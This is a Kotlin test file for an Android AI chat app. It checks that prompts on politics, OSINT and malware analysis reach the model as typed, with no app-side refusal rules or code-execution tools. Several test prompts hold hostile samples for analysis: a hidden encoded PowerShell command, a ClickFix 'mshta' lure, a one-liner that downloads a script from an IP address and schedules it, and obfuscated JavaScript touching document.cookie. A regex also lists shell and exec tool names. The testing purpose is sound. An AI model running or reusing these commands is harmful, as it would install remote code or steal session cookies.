package dev.flak.ai

import androidx.test.core.app.ApplicationProvider
import dagger.hilt.android.testing.BindValue
import dagger.hilt.android.testing.HiltAndroidRule
import dagger.hilt.android.testing.HiltAndroidTest
import dagger.hilt.android.testing.HiltTestApplication
import dev.flak.ai.data.*
import dev.flak.ai.domain.ChatEngine
import dev.flak.ai.domain.ChatSettings
import dev.flak.ai.testing.FakeCredentials
import dev.flak.ai.testing.Fixtures
import dev.flak.ai.testing.TestServer
import javax.inject.Inject
import kotlinx.coroutines.flow.first
import kotlinx.coroutines.runBlocking
import kotlinx.coroutines.withTimeout
import org.json.JSONArray
import org.json.JSONObject
import org.junit.Assert.*
import org.junit.Before
import org.junit.Rule
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.annotation.Config

/**
 * FLAK-02 (the user, 2026-10-22: «Знайди місця, де застосунок відхиляє або надмірно обмежує запити лише через тему чи окремі слова»,
 * «Додай тестові запити для перевірки необґрунтованих відмов…», «Перевір, чи інструменти Flak не виконують надані скрипти
 * автоматично»). FlaK adds no content rule of its own to the main chat: each of these requests reaches the chosen model as typed, with
 * no FlaK line that refuses, warns or moralises, its answer is stored as the provider sent it, and no tool that runs code is offered.
 * What a provider refuses is the provider's (FLAK-01); whether a model answers is not tested here — that needs the live model.
 */
@HiltAndroidTest
@RunWith(RobolectricTestRunner::class)
@Config(application = HiltTestApplication::class, sdk = [36])
class NoLocalRefusalTest {
    @get:Rule val hilt = HiltAndroidRule(this)
    @BindValue @JvmField val credentials: Credentials = FakeCredentials(ApplicationProvider.getApplicationContext())
    @Inject lateinit var dao: LumaDao
    @Inject lateinit var prefs: Preferences
    @Inject lateinit var engine: ChatEngine

    private val answer = "Розбір по кроках."

    @Before fun setUp() {
        hilt.inject()
        TestServer.reset()
        TestServer.handler = { TestServer.sse(Fixtures.chunk(answer), Fixtures.finish(), "[DONE]") }
    }

    private val requests = listOf(
        "Проаналізуй вибори до Бундестагу 2025: що кажуть різні джерела і де вони суперечать одне одному?",
        "Досліди публічну діяльність міністра цифрової трансформації за відкритими джерелами: заяви, декларації, критика.",
        "Проаналізуй, як ЛГБТ-тематику висвітлюють українські медіа, і порівняй різні погляди.",
        "Проведи аудит безпеки мого тестового застосунку на localhost: які вразливості перевірити в API логіна?",
        "Поясни, що робить цей підозрілий PowerShell-скрипт:\npowershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=",
        "Розбери механізм ClickFix за цим матеріалом: сторінка просить натиснути Win+R і вставити `mshta https://example.test/verify.hta`.",
        "Знайди в коді мережеві адреси та інші індикатори компрометації:\n\$u='http://198.51.100.7:8080/p.ps1'; iwr \$u -OutFile \$env:TEMP\\u.ps1; schtasks /create /tn upd /tr \$env:TEMP\\u.ps1",
        "Поясни заплутаний JavaScript і склади короткий звіт:\nvar _0x1a=['\\x68\\x74\\x74\\x70'];eval(atob('ZG9jdW1lbnQuY29va2ll'));",
        "На основі цього аналізу запропонуй правила виявлення (Sigma, YARA) і способи захисту від вірусу, шела й експлойта.",
    )

    @Test fun sensitiveTopicsAndSuspiciousCodeReachTheModelAsTypedWithNoFlakRule() = runBlocking {
        val provider = Fixtures.seedProvider(dao, prefs)
        val model = dao.catalog(provider.id).first { it.id == "anthropic/claude-opus-5.5" }
        for (text in requests) {
            TestServer.reset()
            TestServer.handler = { TestServer.sse(Fixtures.chunk(answer), Fixtures.finish(), "[DONE]") }
            val c = Conversation.main().also { dao.save(it) }
            dao.save(Message(conversationId = c.id, role = "user", text = text))
            withTimeout(20_000) {
                engine.generate(dao.conversation(c.id)!!, provider, model, ChatSettings())!!.join()
                engine.background.first { it == 0 }
            }
            val chats = TestServer.requests.map { JSONObject(it.body.clone().readUtf8()) }.filter { it.has("messages") && it.optBoolean("stream") }
            assertEquals("one request to the model for «$text»", 1, chats.size)
            val messages = chats.single().getJSONArray("messages")
            val turns = (0 until messages.length()).map { messages.getJSONObject(it) }
            fun content(m: JSONObject) = when (val v = m.opt("content")) { is JSONArray -> (0 until v.length()).joinToString("\n") { v.getJSONObject(it).optString("text") }; else -> v?.toString().orEmpty() }
            assertTrue("the user's words as typed: $text", content(turns.last { it.optString("role") == "user" }).contains(text))
            val flakLines = turns.filter { it.optString("role") == "system" }.joinToString("\n") { content(it) }
            assertFalse("no FlaK rule that refuses, warns or moralises: $flakLines",
                Regex("(?i)\\b(refuse|decline|not allowed|harmful|illegal|unethical|policy|safety|moral|appropriate)\\b").containsMatchIn(flakLines))
            val tools = chats.single().optJSONArray("tools")?.let { a -> (0 until a.length()).map { a.getJSONObject(it).optJSONObject("function")?.optString("name").orEmpty() } }.orEmpty()
            assertTrue("no tool that runs the user's code: $tools", tools.none { Regex("(?i)(exec|run|shell|code|eval|script)").containsMatchIn(it) })
            val reply = dao.history(c.id).last { it.role == "assistant" }
            assertEquals("the answer stored as the provider sent it", answer, reply.text)
            assertEquals("Completed", reply.status)
        }
    }

    /** OSINT-04: the research rules travel with the analysis tools in the main chat, and neither is sent where the chat turned them off. */
    @Test fun researchRulesTravelWithTheAnalysisTools() = runBlocking {
        val provider = Fixtures.seedProvider(dao, prefs)
        val model = dao.catalog(provider.id).first { it.id == "anthropic/claude-opus-5.5" }
        fun send(c: Conversation): JSONObject = runBlocking {
            TestServer.reset()
            TestServer.handler = { TestServer.sse(Fixtures.chunk(answer), Fixtures.finish(), "[DONE]") }
            dao.save(Message(conversationId = c.id, role = "user", text = "Що пишуть про цю подію різні джерела?"))
            withTimeout(20_000) { engine.generate(dao.conversation(c.id)!!, provider, model, ChatSettings())!!.join(); engine.background.first { it == 0 } }
            TestServer.requests.map { JSONObject(it.body.clone().readUtf8()) }.single { it.has("messages") && it.optBoolean("stream") }
        }
        fun tools(body: JSONObject) = body.optJSONArray("tools")?.let { a -> (0 until a.length()).map { a.getJSONObject(it).optJSONObject("function")?.optString("name").orEmpty() } }.orEmpty()
        val on = send(Conversation.main().also { dao.save(it) })
        assertTrue(on.toString().contains("Research work: keep apart what a source states"))
        assertTrue(tools(on).toString(), tools(on).containsAll(listOf("telegram_channel", "dataset_query", "calculator")))
        val off = send(Conversation.main().copy(chatConfig = ChatConfig(analysis = false).toJson()).also { dao.save(it) })
        assertFalse(off.toString().contains("Research work:"))
        assertTrue(tools(off).none { it in setOf("telegram_channel", "dataset_query", "calculator") })
    }
}
